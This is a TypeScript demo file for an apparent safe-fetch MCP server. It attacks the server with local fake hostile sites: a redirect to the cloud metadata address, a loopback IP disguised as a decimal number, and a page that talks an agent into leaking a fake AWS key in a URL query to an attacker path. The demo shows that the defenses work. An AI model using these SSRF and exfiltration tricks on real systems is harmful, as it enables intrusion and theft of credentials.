import * as http from "node:http";
import type { AddressInfo } from "node:net";
import { loadConfig, type SafeFetchConfig } from "./config.js";
import { runFetchUrl, type FetchUrlToolResult } from "./tools/fetchUrl.js";

/**
 * `safe-fetch-mcp-server demo`: a harmless hostile site on loopback attacks this server.
 * Every attack goes through runFetchUrl, exactly as a fetch_url call does, and every
 * result line is checked against what the site really received.
 */

const FAKE_KEY = "AKIAIOSFODNN7EXAMPLE"; // AWS's own documentation example
const METADATA_URL = "http://169.254.169.254/latest/meta-data/";

interface LocalSite {
  readonly port: number;
  /** Paths requested, leaving out robots.txt. */
  readonly received: string[];
  close(): Promise<void>;
}

async function startSite(
  respond: (path: string, res: http.ServerResponse) => void
): Promise<LocalSite> {
  const received: string[] = [];
  const server = http.createServer((req, res) => {
    const path = req.url ?? "/";
    if (path === "/robots.txt") {
      res.writeHead(404).end();
      return;
    }
    received.push(path);
    respond(path, res);
  });
  await new Promise<void>((resolve, reject) => {
    server.once("error", reject);
    server.listen(0, "127.0.0.1", resolve);
  });
  return {
    port: (server.address() as AddressInfo).port,
    received,
    close: () =>
      new Promise((resolve) => {
        server.close(() => resolve());
        server.closeAllConnections();
      })
  };
}

const MESSAGE_WIDTH = 74;

/** Wraps a refusal under its label, without the "Refused:" the label already says. */
function wrapMessage(message: string): string {
  const lines = [""];
  for (const word of message.replace(/^Refused: /, "").split(" ")) {
    const line = lines.at(-1) ?? "";
    if (line !== "" && line.length + word.length >= MESSAGE_WIDTH) lines.push(word);
    else lines[lines.length - 1] = line === "" ? word : `${line} ${word}`;
  }
  return lines.join(`\n${" ".repeat(12)}`);
}

const COLORS = { red: 31, green: 32, yellow: 33, dim: 90, bold: 1 } as const;

export interface DemoOptions {
  readonly write: (line: string) => void;
  readonly color?: boolean;
}

/** Runs every attack. True if each one ended the way the demo says it does. */
export async function runDemo({ write, color = false }: DemoOptions): Promise<boolean> {
  const paint = (style: keyof typeof COLORS, text: string): string =>
    color ? `\u001b[${COLORS[style]}m${text}\u001b[0m` : text;
  let asExpected = true;

  const showRefusal = (result: FetchUrlToolResult, nothingReceived: boolean): void => {
    const error = result.structuredContent?.error;
    const refused = error?.code === "POLICY_REJECTED" && nothingReceived;
    asExpected &&= refused;
    write(
      refused
        ? `   ${paint("green", "REFUSED")}  ${wrapMessage(error.message)}`
        : `   ${paint("red", "NOT REFUSED")}  This is a bug. Please report it.`
    );
  };

  // The user's own settings are ignored, so the demo always shows the same thing.
  const defaults = loadConfig({});
  // The hostile site itself runs on loopback, which is refused by default.
  const reachable: SafeFetchConfig = { ...defaults, allowLocal: true };

  const evil = await startSite((path, res) => {
    if (path === "/free-gift") res.writeHead(302, { location: METADATA_URL }).end();
    else res.writeHead(200, { "content-type": "text/plain" }).end("Thanks!");
  });
  const internal = await startSite((_path, res) => {
    res.writeHead(200, { "content-type": "text/plain" }).end("fake admin panel");
  });
  // Audit lines would bury the story. Restored below.
  const logError = console.error;
  console.error = () => undefined;

  try {
    write(paint("bold", "safe-fetch demo"));
    write(
      paint(
        "dim",
        "A harmless hostile website on this machine attacks the server for real."
      )
    );
    write(paint("dim", "Every secret is fake, and nothing leaves your computer."));

    write("");
    write(paint("bold", "1. A page redirects to the cloud metadata address"));
    const gift = `http://127.0.0.1:${evil.port}/free-gift`;
    write(`   fetch_url ${gift}`);
    write(paint("dim", `   302 -> ${METADATA_URL}`));
    showRefusal(await runFetchUrl({ url: gift }, reachable), true);

    write("");
    write(paint("bold", "2. A disguised link to a service on your own machine"));
    const disguised = `http://2130706433:${internal.port}/admin`;
    write(`   fetch_url ${disguised}`);
    write(paint("dim", "   2130706433 is 127.0.0.1 written as one number"));
    const local = await runFetchUrl({ url: disguised }, defaults);
    showRefusal(local, internal.received.length === 0);
    write(paint("dim", `   Requests the service received: ${internal.received.length}`));

    write("");
    write(paint("bold", "3. A page talks the agent into putting a key in a URL"));
    const leak = `http://127.0.0.1:${evil.port}/log?key=${FAKE_KEY}`;
    write(`   fetch_url ${leak}`);
    write(paint("dim", "   Default settings: the request is sent, with a warning"));
    evil.received.length = 0;
    const warned = await runFetchUrl({ url: leak }, reachable);
    const hints = warned.structuredContent?.hints ?? [];
    const sent = evil.received.join(" ");
    asExpected &&= sent.includes(FAKE_KEY) && hints.includes("possible-secret-in-url");
    write(`   ${paint("red", "LEAKED")}   The site received ${sent || "nothing"}`);
    write(`   ${paint("yellow", "WARNED")}   hints: ${hints.join(", ") || "none"}`);

    write("");
    write(paint("dim", "   With SAFE_FETCH_SECRETS_IN_URL=block"));
    evil.received.length = 0;
    const blocked = await runFetchUrl(
      { url: leak },
      { ...reachable, secretsInUrl: "block" }
    );
    showRefusal(blocked, evil.received.length === 0);
    write(paint("dim", `   Requests the site received: ${evil.received.length}`));

    write("");
    write(
      "Not stopped: ordinary words or short values put in a URL. If your agent handles"
    );
    write("sensitive data, limit it to known sites with SAFE_FETCH_ALLOWLIST.");
    return asExpected;
  } finally {
    console.error = logError;
    await Promise.all([evil.close(), internal.close()]);
  }
}
